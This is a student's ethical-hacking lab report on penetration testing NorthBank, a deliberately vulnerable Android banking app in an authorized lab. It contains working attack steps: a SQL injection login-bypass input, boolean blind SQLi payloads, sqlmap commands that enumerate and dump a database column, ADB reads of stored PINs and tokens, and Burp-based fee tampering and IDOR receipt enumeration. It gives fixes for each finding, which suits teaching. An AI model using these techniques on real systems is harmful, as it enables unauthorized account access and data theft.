# Lab 08 - Mobile Application Penetration Testing (Android)

**Muhammad Mudabbir bin Shahren** · UniKL · IKB31603 Ethical Hacking

I used NorthBank in LDPlayer. The lecturer’s CampusDesk example helped me organize the work. My first question at each stage was simple. What does this screenshot actually prove?

## 🧭 Where to start

Stages 1–2 cover the Android package, stages 3–4 cover the running app, and stages 5–9 cover the app and server responses.

1. [Hardcoded secrets in the APK](#f1)

2. [Base64 encoding and the audit value](#f2)

3. [Plaintext backup in external storage](#f3)

4. [Sensitive information in Logcat](#f4)

5. [Admin console and API access](#f5)

6. [Login bypass and SQL injection](#f6)

7. [Boolean blind SQL injection in loan lookup](#f7)

8. [Transfer fee discrepancy](#f8)

9. [Receipt ownership and IDOR](#f9)

## Setup used for the lab

- **Android emulator:** LDPlayer with NorthBank installed.
- **Static inspection:** JADX GUI for the APK's manifest, resources and decompiled Java.
- **Device inspection:** ADB for Logcat, the local backup file and launching an Android activity.
- **Traffic inspection:** Burp Suite Proxy and Repeater. LDPlayer used the Windows Burp listener on port `8089`.
- **SQL injection confirmation:** sqlmap in Kali against the lecturer's authorized lab API.

Each tool answered a different question. JADX showed what was packaged in the APK. ADB showed what the running emulator stored or logged. Burp showed requests and responses. After a manual true/false comparison, sqlmap helped confirm the loan lookup finding.

### Route map

| Stage | What I checked | Tool | Result |
| --- | --- | --- | --- |
| 1. Inspect the APK | Packaged constants, resources and Base64 helper code | JADX | Findings 1–2 |
| 2. Inspect the running app | Plaintext backup and diagnostic logs | ADB | Findings 3–4 |
| 3. Test an Android component | Exported admin activity and admin API response | JADX, ADB and Burp | Finding 5 |
| 4. Compare API logins | Failed login versus modified login | Burp | Finding 6 |
| 5. Test a lookup | True/false loan responses and one audit value | Burp and sqlmap | Finding 7 |
| 6. Test a transaction | Normal fee versus edited fee and server result | App and Burp | Finding 8 |
| 7. Test record ownership | My receipt versus another user's receipt | App and Burp | Finding 9 |

## 💻 Before Stage 1 – Read the tools

**JADX** displays the code and resources packaged in an Android app (APK). **Android Debug Bridge (ADB)** connects a computer to an Android device or emulator. **Logcat** displays Android log messages. **Burp Suite** records the requests sent by the app and the responses returned by the server.

**How to read the blocks.** Tool paths and recorded output are examples to read. The command blocks identify the terminal or Burp view where each step belongs. Blocks marked **Practice** use local sample values. Their expected output is separate from my original lab results. Black bars cover credentials, tokens, reusable secrets and network details. Demo records and flags remain visible.

### Step 0.1 – Enable LDPlayer network bridging

Open **LDPlayer Settings → Network** on the Windows host. In my lab, I enabled **Network** and **Network bridging**, selected the active Windows network card and left the IP setting on **Obtain automatically**. Save the settings and let LDPlayer restart if it requests that.

![LDPlayer Network settings with bridging enabled and the adapter name blurred](images/Lab-8/setup-bridge.png)

*Figure 0.1. Network bridging is enabled in this LDPlayer setup. The adapter name is blurred.*

Bridging was part of my working lab configuration. If your emulator and host already communicate through another LDPlayer network mode, check the connection before changing it.

### Step 0.2 – Find the Windows host address

Open **Windows PowerShell** on the host computer and run:

```powershell
ipconfig
```

Find the IPv4 address of the Windows network adapter that LDPlayer can reach. Call it `<WINDOWS_HOST_IP>` in the next steps. This is the **Burp host address**. It is separate from the lecturer's banking API address on the VPN. The address `127.0.0.1` inside Android points back to Android, so it is not the host address to enter in the emulator.

### Step 0.3 – Configure the Burp listener

In **Burp Suite → Settings → Tools → Proxy → Proxy listeners**, choose **Add**. Set the listener port to `8089` for this recorded setup and bind it to `<WINDOWS_HOST_IP>`. Any free port can work when the same port is used in Burp and Android. Confirm that the listener shows as **Running**. My Burp also had a separate loopback listener on `127.0.0.1:8080`; the emulator used the host listener on port `8089`.

![Burp Proxy listeners showing a running host listener with its IP blurred](images/Lab-8/setup-burp-listener.png)

*Figure 0.2. The running host listener uses port 8089. Listener addresses are blurred.*

### Step 0.4 – Set the Android Wi-Fi proxy

Inside **LDPlayer → Android Settings → Network & internet → Wi-Fi**, open the connected network's details. Set **Proxy** to **Manual**. Enter `<WINDOWS_HOST_IP>` as **Proxy hostname** and `8089` as **Proxy port**, then save. The port must match Burp. The Wi-Fi name and host address are blurred in Figure 0.3.

![Android Wi-Fi proxy set to Manual with port 8089 and host address blurred](images/Lab-8/setup-wifi-proxy.png)

*Figure 0.3. The Android Wi-Fi proxy points to the Burp listener on the Windows host.*

### Step 0.5 – Check that Android can reach Burp

In LDPlayer's browser, open `http://<WINDOWS_HOST_IP>:8089`. My browser displayed **Welcome to Burp Suite**.

![Android browser displaying Welcome to Burp Suite with the host address blurred](images/Lab-8/setup-burp-welcome.png)

*Figure 0.4. The welcome page confirms that the Android browser could reach the Burp listener.*

#### Optional troubleshooting — Wi-Fi proxy is set but traffic is missing

I needed this extra step in my LDPlayer session. **Use it only if the manual Wi-Fi proxy is configured and the browser or NorthBank still does not reach Burp.** First run `adb devices` in Windows PowerShell and confirm that the emulator has the status `device`.

Check the device-wide Android proxy value:

```powershell
adb shell settings get global http_proxy
```

![ADB global proxy query returned null](images/Lab-8/setup-proxy-null.png)

*Figure 0.5. The first query returned `null`. That shows the device-wide proxy value was unset. It does not prove that the separate Wi-Fi proxy was unset or that Chrome bypassed it.*

If your Wi-Fi proxy test still fails, set the device-wide value to the **same Windows host IP and Burp port** used in Steps 0.3 and 0.4. Replace `<WINDOWS_HOST_IP>` with the actual address from `ipconfig`. Do not type the angle brackets.

```powershell
adb shell settings put global http_proxy <WINDOWS_HOST_IP>:8089
adb shell settings get global http_proxy
```

![ADB command setting the device-wide proxy with host address blurred](images/Lab-8/setup-proxy-set.png)

*Figure 0.6. The command to set the global proxy returned to the prompt without an error.*

![ADB query confirming the device-wide proxy and port with host address blurred](images/Lab-8/setup-proxy-confirm.png)

*Figure 0.7. The follow-up query returned the saved host and port 8089.*

The host address from my original lab is blurred in the figures. Your host IP can differ. After the check, retry the Android browser and look for the welcome page, then inspect NorthBank traffic in Burp. A saved proxy value alone confirms the setting, not successful traffic interception.

If the setting was originally `null` and you want to restore that state after the lab, run:

```powershell
adb shell settings delete global http_proxy
adb shell settings get global http_proxy
```

**Expected result after restoration.** The query returns `null`. Do this when you no longer need the device-wide proxy. It can otherwise affect later emulator browsing when Burp is closed.

Finally, open NorthBank and check **Burp → Proxy → HTTP history** for one ordinary NorthBank request and response. The welcome page checks listener reachability. The HTTP history entry confirms that app traffic used this proxy. Android's Wi-Fi proxy settings may be ignored by some apps, so check the app's actual traffic.

### Step 0.6 – Check the emulator connection

My Windows terminal showed this command in the LDPlayer folder.

```bat
adb devices
```

`adb` starts the Android command-line tool. `devices` lists the devices it recognizes. I checked the status column because the emulator had appeared as `offline` earlier in the lab.

Run this in **Windows PowerShell** or Command Prompt. First open LDPlayer and NorthBank. If `adb` is unavailable, open a terminal in LDPlayer's ADB installation folder and run it there.

```powershell
adb version
adb devices
adb shell echo connected
```

**Expected result.** `adb devices` lists `emulator-5554    device` or another connected device. The final command prints `connected`. If the status is `offline`, reconnect the emulator before continuing.

![The emulator is listed as device. This confirms the ADB connection.](images/Lab-8/setup-195647.png)

*Figure 0. The emulator is listed as device. This confirms the ADB connection.*

The ADB connection and proxy check answer different questions. After ADB lists the emulator, I use Burp's HTTP history to check that NorthBank reaches the lab API.

---

<a id="f1"></a>

## Stage 1 – Hardcoded secrets in the APK

I wanted to see which values were still readable after NorthBank was compiled.

### Step 1.1 – Find the configuration class

I opened `NorthBank.apk` in JADX GUI. Under Source code, I followed the package tree.

```text
Source code → com.northbank.mobile → ConfigHelper
```

I compared `DEFAULT_SERVER_URL`, `INTERNAL_API_KEY` and `INTERNAL_STAFF_SECRET`. The first identifies the server. The other two contain values embedded in the app.

![The staff-secret field contains the lab flag.](images/Lab-8/config-200608.png)

*Figure 1.1. The staff-secret field contains the lab flag.*

### Step 1.2 – Compare the packaged resources

I opened the resource file in JADX and noted the merchant code for Stage 3.

```text
Resources → res → values → strings.xml
```

![The XML includes the default API URL and internal merchant code.](images/Lab-8/resources-200740.png)

*Figure 1.2. The XML includes the default API URL and internal merchant code.*

**Lab flag**  `FLAG{STATIC_HARDCODED_API_SECRET}`

**What I learned.** The compiled APK still contained readable constants. Keep privileged keys on the server and rotate any exposed keys.

---

<a id="f2"></a>

## Stage 2 – Base64 encoding and the audit value

I wanted to understand why an unreadable string could still expose its contents.

### Step 2.1 – Read the method names

In `CryptoHelper`, I saw that the app used Base64. The methods converted between bytes and text without an encryption key.

![The encode and decode methods both use Base64.](images/Lab-8/codec-200913.png)

*Figure 2.1. The encode and decode methods both use Base64.*

### Step 2.2 – Compare the input and output

Burp Decoder displayed a readable flag. The encoded input is masked in this copy.

![The output is readable without an encryption key.](images/Lab-8/decoder-201025.png)

*Figure 2.2. The output is readable without an encryption key.*

**Practice · PowerShell**

```powershell
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('SGVsbG8='))
```

**Expected output.** `Hello`. The inner call turns the sample into bytes. The outer call reads those bytes as UTF-8 text.

**Lab flag**  `FLAG{WEAK_CRYPTO_BASE64_ENCODING}`

**What I learned.** Base64 changes how data is represented. It provides no confidentiality. For sensitive data that must stay on the device, use AES-GCM with a unique nonce and an Android Keystore key.

---

<a id="f3"></a>

## Stage 3 – Plaintext backup in external storage

I checked how the backup was created, whether it existed and what format the app saved.

### Step 3.1 – Trace the backup in JADX

The lab chat identifies `LoginActivity.onCreate()` as the startup trigger. The code below shows the next part. The app decoded `backup_b64` and handed the result to the backup writer.

```text
LoginActivity → syncDeviceDiagnostics() → LocalBackupHelper.writeBackupContent()
```

![The app decodes the backup before saving it.](images/Lab-8/diagnostics-203202.png)

*Figure 3.1. The app decodes the backup before saving it.*

![The helper prefers external media storage and defines fallback locations.](images/Lab-8/storage-202108.png)

*Figure 3.2. The helper prefers external media storage and defines fallback locations.*

### Step 3.2 – Read the ADB directory listing

I used the `ls -l` output to check the filename, size and modification time. The option `-l` means long format. This output establishes that a file existed.

![The file was 162 bytes and was last modified on 17 December at 20:22.](images/Lab-8/listing-202425.png)

*Figure 3.3. The file was 162 bytes and was last modified on 17 December at 20:22.*

### Step 3.3 – Compare the listing with the file contents

The `cat` output in the same capture displayed the saved text. The merchant identifier matched Stage 1. The offline PIN was readable in the original, so I covered it here.

![The backup shows readable fields and the lab flag.](images/Lab-8/backup-202425.png)

*Figure 3.4. The backup shows readable fields and the lab flag.*

**Practice · PowerShell** — Open PowerShell in the extracted guide folder. These commands demonstrate the difference using this guide as a harmless file.

```powershell
Get-Item .\README.md | Select-Object Name, Length
Get-Content .\README.md -TotalCount 1
```

**Expected output.** The first line reports the filename and size in bytes. The second prints the title. Only the second shows what is inside. The follow-up inspection of NorthBank's private preferences XML is recorded in Step 3.4.

### Commands I used for Step 3.2 and 3.3

Enter these in **Windows PowerShell** or Command Prompt while LDPlayer is running. The first command checks the connection. The second lists the backup directory. The third reads the file.

```powershell
adb devices
adb shell ls -l /sdcard/Android/media/com.northbank.mobile/
adb shell cat /sdcard/Android/media/com.northbank.mobile/northbank_backup.txt
```

**Expected result.** The listing shows `northbank_backup.txt`, its size and timestamp, as in Figure 3.3. The file output contains named fields and the lab flag, as in Figure 3.4. Cover the offline PIN if you share the output. If the file is absent, reopen NorthBank and check the exact path in `LocalBackupHelper` before repeating the read.

### Step 3.4 – Inspect private SharedPreferences after login

In the follow-up session, the file initially contained `<map />`. After the member dashboard opened, I ran this in **Windows Command Prompt**:

```cmd
adb shell run-as com.northbank.mobile cat shared_prefs/northbank_session.xml
```

The XML now contained `cached_session_pin` and `auth_token` as readable values, along with member fields. The command uses the lab application's UID through `run-as`; it does not demonstrate access by another ordinary application. The PIN and token values are covered in this report copy.

![Private SharedPreferences containing cached PIN and session token fields with values redacted](images/Lab-8/sharedprefs-redacted.png)

*Figure 3.5. The populated private preferences file after login. PIN and token values are redacted.*

The `last_lab_flag` value records the SQL injection login used in the follow-up. It is separate from the external-backup flag below.

**Lab flag**  `FLAG{INSECURE_LOCAL_STORAGE_BACKUP}`

**What I learned.** The external backup and private preferences both contained sensitive plaintext in this lab. Reading the private file through run-as used the application's UID; it does not prove another ordinary app could read it. Remove cached PINs and protect any necessary persisted session data.

---

<a id="f4"></a>

## Stage 4 – Sensitive information in Logcat

I checked whether the app recorded sensitive information outside its visible login screen.

### Step 4.1 – Read the Logcat fields

In the saved Logcat capture, `D` marks a debug message and `NorthBankDebug` is the app’s tag. The event name follows the tag.

Run this in **Windows PowerShell** with the emulator connected.

```powershell
adb logcat -d -s NorthBankDebug:D
```

`-d` prints the log collected so far and exits. `-s NorthBankDebug:D` limits output to this tag at debug level. To watch new entries while using the app, leave out `-d` and press **Ctrl+C** when finished.

```powershell
adb logcat -s NorthBankDebug:D
```

**Expected result.** Look for a `Login attempt` line and a separate initialization line. Figure 4.1 shows both. Cover credentials and any session values in a shared screenshot.

![The login attempt and initialization are separate events.](images/Lab-8/log-202555.png)

*Figure 4.1. The login attempt and initialization are separate events.*

### Step 4.2 – Separate the two events

The first login event contained username and password fields. The initialization event contained the build flag. A later saved Logcat capture shows another login attempt, a `Login success` entry with token and staff-secret fields, and a `Dashboard active` entry with a checksum field. The values are covered in the public copy.

![Later Logcat entries showing login success and dashboard activity with sensitive values masked](images/Lab-8/log-later-redacted.png)

*Figure 4.2. The later capture shows login success and dashboard activity. Passwords, token, staff secret, checksum and server address are masked.*

**Lab flag**  `FLAG{LOGCAT_SENSITIVE_DATA_LEAK}`

**What I learned.** A masked password field on screen cannot protect a copy in the log. Remove credential logging and review release builds for sensitive diagnostic output.

---

<a id="f5"></a>

## Stage 5 – Admin console and API access

I separated two questions. Did Android display the console? Did the server return privileged data?

### Step 5.1 – Identify the screen

An activity is an Android component that can display a screen. The class below prepares the admin console layout. An export setting belongs to the manifest, which is separate from this class.

In **JADX GUI**, open `AndroidManifest.xml` and locate `AdminPanelActivity`. The manifest capture shows `android:exported="true"`. The separate class capture shows the screen code.

![NorthBank AndroidManifest declaration for AdminPanelActivity with exported set to true](images/Lab-8/manifest-admin-exported.png)

*Figure 5.1. AndroidManifest.xml declares AdminPanelActivity with `android:exported="true"`.*

![The class initializes the admin console layout.](images/Lab-8/activity-200434.png)

*Figure 5.2. The class initializes the admin console layout.*

### Step 5.2 – Open the activity from Windows

While signed out of NorthBank, run this in **Windows PowerShell** with the emulator connected.

```powershell
adb shell am start -n com.northbank.mobile/.AdminPanelActivity
```

`am start` asks Android to launch an activity. `-n` gives its full component name. Check LDPlayer for the internal console, then check Burp's **Proxy → HTTP history** for the corresponding admin request. The follow-up session recorded an empty preferences file and rejected admin login before this command. ADB returned `Starting: Intent { cmp=com.northbank.mobile/.AdminPanelActivity }`, and the management console appeared before the later successful member login.

![NorthBank management console after the recorded signed-out ADB launch](images/Lab-8/admin-console-signed-out.png)

*Figure 5.3. The management console appeared after the recorded signed-out ADB launch.*

### Step 5.3 – Read the server result

In Burp row 8, the original request had no bearer token. A bearer token normally represents a session. The response returned HTTP 200 and an admin flag.

![The server reported success and returned the admin flag.](images/Lab-8/admin-013534.png)

*Figure 5.4. The server reported success and returned the admin flag.*

The manifest documents the exported setting. Figure 5.3 supplies the in-app console result, and Figure 5.4 shows the earlier API response. The signed-out context is established by the recorded empty preferences, rejected login and ADB launch sequence; the console screenshot alone shows the resulting screen.

**Lab flag**  `FLAG{EXPORTED_ACTIVITY_AUTH_BYPASS}`

**What I learned.** Restrict access to internal activities and require the server to verify the user’s identity and admin role before returning privileged data.

---

<a id="f6"></a>

## Stage 6 – Login bypass and SQL injection

I compared the rejected login with the successful response and checked the account’s role.

### Step 6.1 – Establish the baseline

A baseline is the ordinary result used for comparison. Burp row 7 returned HTTP 401 and an invalid-credentials message.

In **Burp Suite**, open **Proxy → HTTP history**, select `POST /login.php`, then choose **Send to Repeater**. Use a test password that is incorrect. Press **Send** and inspect the response panel.

**Expected result.** Burp row 7 returned HTTP 401 and `Invalid username or password.` The username and password are covered in the public screenshot.

![The response body shows that authentication failed.](images/Lab-8/rejected-013559.png)

*Figure 6.1. The response body shows that authentication failed.*

### Step 6.2 – Read the account returned

Row 9 returned HTTP 200. I checked the response body too. It showed `success: true`, user 101 and `is_admin: false`. The lab identified the result as a SQL injection login bypass.

In the **same Burp Repeater request**, I changed only the username field to the lab's recorded input. I kept the same incorrect password and pressed **Send**.

```text
username: nur.ain' -- 
password: [the same incorrect test password]
```

The space after the two hyphens matters for the recorded input. The result was HTTP 200, a session token, and `is_admin: false`. Do not paste a live bearer token into a public report. Figure 6.3 shows the dashboard after this test.

![The successful response identifies a member account. The token is covered.](images/Lab-8/accepted-013605.png)

*Figure 6.2. The successful response identifies a member account. The token is covered.*

**Practice · PowerShell**

```powershell
$member = '{"success":true,"is_admin":false}' | ConvertFrom-Json
$member.success
$member.is_admin
```

**Expected output.** `True` followed by `False`. The first value describes the outcome. The second describes the user’s role.

### Step 6.3 – Confirm the result in NorthBank

After sending the same lab username input through NorthBank, the app opened Nur Ain's member dashboard. The screen displayed the login bypass flag. This is the in-app result to pair with the HTTP 200 response in Figure 6.2.

![NorthBank member dashboard showing Nur Ain and the login bypass flag](images/Lab-8/stage6-dashboard-222152.png)

*Figure 6.3. NorthBank displayed Nur Ain's dashboard and `FLAG{SQLI_LOGIN_BYPASS_SUCCESS}`.*

The app view confirms that this login reached the member dashboard. It does not indicate administrator access. Figure 6.2 identifies the returned account as `is_admin: false`.

**Lab flag**  `FLAG{SQLI_LOGIN_BYPASS_SUCCESS}`

**What I learned.** Use a parameterized lookup to keep user input separate from SQL instructions. Verify the password against a salted password hash before issuing a session.

---

<a id="f7"></a>

## Stage 7 – Boolean blind SQL injection in loan lookup

The newly supplied archive contains the app lookup, Burp comparison and sqlmap captures for this finding. I kept the recorded results beside the steps that produced them.

### Step 7.1 – Capture an ordinary lookup

Sign in to NorthBank, open **Loan Application Status**, and look up reference ID `1`. The app displayed an approved loan record.

![NorthBank Loan Application Status showing reference ID 1 and its record](images/Lab-8/stage7-app-lookup.png)

*Figure 7.1. The app found the ordinary reference ID 1.*

In **Burp → Proxy → HTTP history**, select `GET /loan_status.php?ref_id=1` and choose **Send to Repeater**. Keep the session's Authorization header.

![Burp baseline loan lookup with session and server address obscured](images/Lab-8/stage7-burp-baseline.png)

*Figure 7.2. The baseline API response reports `found: true` for reference ID 1. The bearer token and address are obscured.*

### Step 7.2 – Compare two responses in Burp Repeater

The two URL encoded values below came from the original lab notes. Change only `ref_id` in the Repeater request. Press **Send** for each value and compare the response bodies.

```text
True case:  ref_id=1%27%20AND%20%271%27%3D%271
False case: ref_id=1%27%20AND%20%271%27%3D%272
```

The first modified response included `"found":true`. The second included `"found":false`. Both screenshots show HTTP 200, so the comparison reached the application. Earlier requests containing raw spaces returned HTTP 400. That error was a request formatting problem and is excluded.

![Burp true condition returned found true](images/Lab-8/stage7-burp-true.png)

*Figure 7.3. The true condition returned `found: true`. The token and host address are obscured.*

![Burp false condition returned found false](images/Lab-8/stage7-burp-false.png)

*Figure 7.4. The false condition returned `found: false` with the same type of response.*

### Step 7.3 – Prepare the Kali terminal

Run the following in **Kali Bash**, connected to the lecturer's lab VPN. Replace `<LAB_HOST>` with the address assigned for your lab. At the prompt, paste the bearer token from your own authorized lab session. `read -rs` keeps it off the screen and out of the command text.

```bash
read -rsp 'Lab bearer token: ' NB_TOKEN
echo
export NB_TOKEN
LAB_URL='http://<LAB_HOST>:6443/loan_status.php?ref_id=1'
```

Do not include the square bracket Markdown link syntax from the chat message inside the URL. The URL between single quotes above is the shell value.

### Step 7.4 – Run a limited sqlmap check

Enter this in the **same Kali terminal** so `NB_TOKEN` remains available.

```bash
sqlmap -u "$LAB_URL" -p ref_id  \
  --headers="Authorization: Bearer $NB_TOKEN"  \
  --technique=B --string='"found":true'  \
  --level=1 --risk=1 --threads=1 --batch
```

`-p ref_id` selects the tested parameter. `--technique=B` asks for Boolean based checks. `--string` identifies the true response. `--threads=1` uses one request at a time. The captured sqlmap output identifies `ref_id` as Boolean-based blind and the backend as MySQL.

![sqlmap identified the ref_id parameter and MySQL backend](images/Lab-8/stage7-sqlmap-detection.png)

*Figure 7.5. Detection output identifies the parameter and database engine.*

### Step 7.5 – Identify the database

```bash
sqlmap -u "$LAB_URL" -p ref_id  \
  --headers="Authorization: Bearer $NB_TOKEN"  \
  --technique=B --string='"found":true'  \
  --threads=1 --batch --current-db
```

**Observed result.** The current database was `northbank_db`.

![sqlmap current database output](images/Lab-8/stage7-database.png)

*Figure 7.6. The database name appears in the sqlmap output.*

### Step 7.6 – List tables in that database

```bash
sqlmap -u "$LAB_URL" -p ref_id  \
  --headers="Authorization: Bearer $NB_TOKEN"  \
  --technique=B --string='"found":true'  \
  --threads=1 --batch -D northbank_db --tables
```

**Observed result.** The table list included `loan_applications`.

![sqlmap table list including loan_applications](images/Lab-8/stage7-tables.png)

*Figure 7.7. The `northbank_db` table list includes `loan_applications`.*

### Step 7.7 – Inspect that table's columns

```bash
sqlmap -u "$LAB_URL" -p ref_id  \
  --headers="Authorization: Bearer $NB_TOKEN"  \
  --technique=B --string='"found":true'  \
  --threads=1 --batch -D northbank_db -T loan_applications --columns
```

**Observed result.** The relevant columns included `id` and `audit_flag`.

![sqlmap column list for loan_applications](images/Lab-8/stage7-columns.png)

*Figure 7.8. The table contains both the lookup ID and audit flag fields.*

### Step 7.8 – Read the single lab flag

The original notes restricted the result to one column and application ID `1`.

```bash
sqlmap -u "$LAB_URL" -p ref_id  \
  --headers="Authorization: Bearer $NB_TOKEN"  \
  --technique=B --string='"found":true'  \
  --threads=1 --batch  \
  -D northbank_db -T loan_applications -C audit_flag  \
  --where='id=1' --dump
```

**Observed result.** One `audit_flag` entry contained `FLAG{BOOLEAN_BLIND_SQLI_EXTRACTED}`.

![sqlmap one-row audit flag result](images/Lab-8/stage7-flag-dump.png)

*Figure 7.9. The output shows one audit flag entry for the selected application ID.*

**Lab flag**  `FLAG{BOOLEAN_BLIND_SQLI_EXTRACTED}`

**What I learned.** The true and false response difference is meaningful only after the endpoint accepts both requests. The backend should use parameterized queries and restrict each customer to authorized loan records.

---

<a id="f8"></a>

## Stage 8 – Transfer fee discrepancy

I checked how much the server deducted and what the app displayed.

![NorthBank transfer form displaying a fixed RM5 service fee](images/Lab-8/stage8-form-fee.png)

*Figure 8.1. The app displayed a service fee of RM5 for the RM100 form.*

### Step 8.1 – Calculate the normal deduction

Burp row 16 recorded a successful transfer. I added the amount and service fee to check the total.

In **Burp → Proxy → HTTP history**, open the normal `POST /transfer.php` exchange and compare the JSON request with its response. The recorded request included `recipient_account`, `amount`, `service_fee`, and `reference`. The response shown below recorded `amount: 10`, `service_fee: 5`, and `total_deducted: 15`.

![NorthBank confirms the ordinary RM10 transfer and RM15 total deduction](images/Lab-8/stage8-app-baseline.png)

*Figure 8.2. The app confirmed the ordinary transfer with the RM5 fee.*

![RM10 plus RM5 gives a total deduction of RM15.](images/Lab-8/regular-013614.png)

*Figure 8.3. RM10 plus RM5 gives a total deduction of RM15.*

### Step 8.2 – Compare the modified transfer

Row 24 recorded a different amount and recipient. Its response shows a zero fee. The history capture displays the Original request tab, so I use the intercepted request in Figure 8.4 to show the changed field.

The screenshot of Burp's **Intercept** view shows the request body after `service_fee` was changed to `0` and before **Forward** was pressed.

![Burp intercepted request showing service_fee set to zero](images/Lab-8/stage8-edited-fee.png)

*Figure 8.4. The intercepted request displays the changed fee. The bearer token and server address are obscured.*

The separate Burp HTTP history capture for row 24 had **Original request** selected and still displayed `5`. Its **response** displayed `0`. Figure 8.4 supplies the missing view of the changed value during interception. The screenshots support the sequence, although they do not put the edited request and the server response in one Burp pane.

```json
{
  "amount": 100,
  "service_fee": 0,
  "recipient_account": "[lab recipient account]",
  "reference": "[lab reference]"
}
```

The JSON above summarizes the fields visible in Figure 8.4. The server response recorded `service_fee: 0`, `total_deducted: 100`, and the lab flag.

![The server recorded RM100 plus RM0 and returned the lab flag.](images/Lab-8/fee-013700.png)

*Figure 8.5. The server recorded RM100 plus RM0 and returned the lab flag.*

### Step 8.3 – Explain the timeout

The app stopped waiting for a reply and displayed a timeout. Burp still recorded a successful server response. The two observations describe different points in the same workflow.

![NorthBank transfer timeout message](images/Lab-8/stage8-timeout.png)

*Figure 8.6. The app reported a timeout while Burp recorded a server response.*

The archive also includes a separate RM10 response with `service_fee: 1` and `total_deducted: 11`.

![Burp response with RM10 amount, RM1 fee and RM11 deducted](images/Lab-8/stage8-rm11-response.png)

*Figure 8.7. A separate server response records the RM11 total.*

**Practice · PowerShell**

```powershell
10 + 5
100 + 0
10 + 1
```

**Expected output.** `15`, `100` and `11`. Figures 8.2–8.7 show the corresponding form, app result and server responses.

**Lab flag**  `FLAG{IMPROPER_VALIDATION_AMOUNT_TAMPERING}`

**What I learned.** The numbers establish the recorded deductions. The server should determine the fee from its own business rules and validate the final total.

---

<a id="f9"></a>

## Stage 9 – Receipt ownership and IDOR

I checked whether the signed-in member had access to a receipt belonging to someone else. This is an insecure direct object reference (IDOR) finding.

### Step 9.1 – Match the account to its own receipt

The login response in Stage 6 identified user 101. In Burp row 35, receipt 1 had `owner_user_id` 101. The receipt number and the owner number refer to different things.

![NorthBank app showing receipt 1 belonging to Nur Ain](images/Lab-8/stage9-app-own-receipt.png)

*Figure 9.1. NorthBank displayed Nur Ain's own receipt after ID 1 was entered.*

In **NorthBank → Digital Transaction Receipt**, enter receipt ID `1`. In **Burp → Proxy → HTTP history**, open the corresponding `GET /receipt.php?receipt_id=1` exchange. Compare `owner_user_id` with the signed-in user's ID from Stage 6.

![The first receipt belongs to the signed-in user.](images/Lab-8/first-013622.png)

*Figure 9.2. The first receipt belongs to the signed-in user.*

![Burp request and response for the signed-in user's receipt 1](images/Lab-8/stage9-burp-own-receipt.png)

*Figure 9.3. Burp connects the request for receipt 1 to its owner field. Token and host address are obscured.*

### Step 9.2 – Compare the second owner

The original exchanges used the same session. Row 36 returned receipt 7 for owner 105, including a confidential note. The matching session and different owner explain the finding.

The original notes next checked a small set of lab receipt IDs. For the saved comparison, enter receipt ID `7` in the app or inspect its recorded Burp response. Keep the same signed-in session. Compare the owner field with Stage 6 again.

```text
GET /receipt.php?receipt_id=1  → owner_user_id 101
GET /receipt.php?receipt_id=3  → owner_user_id 102
GET /receipt.php?receipt_id=7  → owner_user_id 105
```

The archive includes a separate capture of receipt ID `3`, whose owner is `farhan.ali` (user 102). That is the first observed ownership mismatch.

![Burp response for receipt 3 owned by Farhan](images/Lab-8/stage9-burp-receipt3.png)

*Figure 9.4. The same signed-in session received another user's receipt.*

Burp Intruder then tested a small set of lab receipt IDs. Its setup shows `receipt_id` as the changing field and the results include ID 7.

![Burp Intruder setup with receipt ID as the payload position](images/Lab-8/stage9-intruder-setup.png)

*Figure 9.5. Intruder was configured to vary the receipt ID in the lab.*

![Burp Intruder result for receipt 7 with a different owner](images/Lab-8/stage9-intruder-results.png)

*Figure 9.6. The result for ID 7 returned HTTP 200 and identified owner 105.*

![The second receipt belongs to another member.](images/Lab-8/second-013709.png)

*Figure 9.7. The second receipt belongs to another member.*

![NorthBank app showing receipt 7 and its lab flag](images/Lab-8/stage9-app-receipt7.png)

*Figure 9.8. NorthBank displayed receipt 7 and the IDOR lab flag inside the app.*

**Practice · PowerShell**

```powershell
$signedInUser = 101
$signedInUser -eq 101
$signedInUser -eq 105
```

**Expected output.** `True` and then `False`. In PowerShell, `-eq` checks equality. In a real app the server must also check any explicitly granted permissions.

Figures 9.4 and 9.8 now document the cross-account receipt and in-app result that were previously described only in the chat.

**Lab flag**  `FLAG{IDOR_UNAUTHORIZED_RECEIPT_ACCESS}`

**What I learned.** The ownership mismatch is the evidence for insecure direct object reference (IDOR). The server must check permission for each receipt before returning its contents.

## 📝 Revision notes

- **Stage 3.** Which figure proves plaintext storage? Figure 3.4 shows the contents. Figure 3.3 establishes the file’s existence.
- **Stage 6.** Did the login grant administrator access? No. The role field was false.
- **Stage 8.** Did the timeout prove the transfer failed? No. The server recorded success.
- **Stage 9.** Which fields matter? Compare the signed-in user ID with the receipt owner ID, then check the access rules.

## Findings summary

| Finding | Why It Matters | Fix / Mitigate |
| --- | --- | --- |
| 1. Hardcoded secrets | Anyone with the APK can recover embedded keys and staff values. | Keep privileged secrets on the server and rotate exposed keys. |
| 2. Base64 audit value | Base64 can be reversed without a key, exposing the audit value. | Keep the value server-side; if sensitive data must stay on-device, use Android Keystore-backed AES-GCM. |
| 3. Plaintext local storage | The external backup and private preferences contained readable sensitive values in the lab inspection. | Remove cached PINs and tokens from backups; encrypt necessary persisted session data and restrict backups. |
| 4. Sensitive Logcat entries | Login attempts, a session field and a staff-secret field were written to diagnostic logs. | Stop logging credentials and secrets, and review release builds for sensitive log statements. |
| 5. Exported admin activity | The manifest exposes the admin activity, and the console opened during the recorded signed-out sequence. | Restrict the activity and require authenticated admin-role checks on the API. |
| 6. Login bypass | A modified username changed a rejected login into a successful member session. | Use prepared statements for account lookup and verify salted password hashes before issuing a session. |
| 7. Boolean blind SQL injection | True/false loan responses allowed extraction of one audit flag. | Validate the reference ID, bind SQL parameters and check access to each loan record. |
| 8. Transfer fee tampering | The server recorded a lower fee than the app's fixed fee. | Calculate the fee on the server, validate amounts and update balances in one transaction. |
| 9. Receipt IDOR | A member session received a confidential receipt owned by a different user. | Enforce a server-side ownership or explicit permission check for every receipt. |
